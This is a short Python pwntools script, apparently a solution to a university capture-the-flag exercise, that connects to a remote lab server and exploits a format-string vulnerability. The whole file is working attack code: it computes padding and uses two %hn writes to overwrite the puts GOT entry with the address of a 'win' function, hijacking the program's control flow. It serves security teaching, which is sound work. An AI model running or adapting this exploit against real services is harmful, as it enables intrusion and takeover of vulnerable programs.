from urllib import response
from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25197

s = remote(SERVER, PORT, timeout=9999)

elf = ELF("07_call_functions")
win_address = elf.symbols["win"]
puts_address = elf.got["puts"]

win_low  = win_address & 0xffff
win_high = (win_address >> 16) & 0xffff 
already_printed = 8 # two addresses (4 bytes each) are printed before the format string

# modulo 0x10000 to match %hn semantics (16-bit wrap-around)
padding_1 = (win_low - already_printed) % 0x10000  
padding_2 = (win_high - win_low) % 0x10000 

payload  = p32(puts_address)        # lower 16 bits
payload += p32(puts_address + 2)    # upper 16 bits
payload += f"%{padding_1}x".encode()  
payload += b"%7$hn"
payload += f"%{padding_2}x".encode()
payload += b"%8$hn"

s.sendline(payload)

r = s.recvline() 
print(r)